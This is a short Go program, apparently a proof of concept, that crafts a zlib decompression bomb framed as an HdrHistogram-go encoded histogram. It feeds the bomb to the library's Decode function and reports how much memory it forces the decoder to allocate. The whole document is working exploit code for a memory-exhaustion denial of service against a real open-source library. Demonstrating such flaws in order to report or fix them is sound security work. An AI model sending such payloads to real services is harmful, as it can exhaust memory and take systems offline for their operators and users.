package main

import (
	"bytes"
	"compress/zlib"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"runtime"
	"time"

	hdr "github.com/HdrHistogram/hdrhistogram-go"
)

func bomb() {
	// 64 MiB of zeros compresses to ~64 KiB; Decode must buffer ALL of it before any header check.
	payload := make([]byte, 64<<20)
	var z bytes.Buffer
	w := zlib.NewWriter(&z)
	w.Write(payload)
	w.Close()
	var out bytes.Buffer
	binary.Write(&out, binary.BigEndian, uint32(0x1c849314))
	binary.Write(&out, binary.BigEndian, uint32(z.Len()))
	out.Write(z.Bytes())
	b64 := base64.StdEncoding.EncodeToString(out.Bytes())
	fmt.Printf("zip-bomb: %d bytes on the wire -> ", len(b64))
	var ms0, ms1 runtime.MemStats
	runtime.ReadMemStats(&ms0)
	t0 := time.Now()
	_, err := hdr.Decode([]byte(b64))
	runtime.ReadMemStats(&ms1)
	fmt.Printf("Decode pulled %d bytes into memory in %v (err=%v), heap grew %.1f MiB\n",
		64<<20, time.Since(t0).Round(time.Millisecond), err, float64(ms1.TotalAlloc-ms0.TotalAlloc)/(1<<20))
}
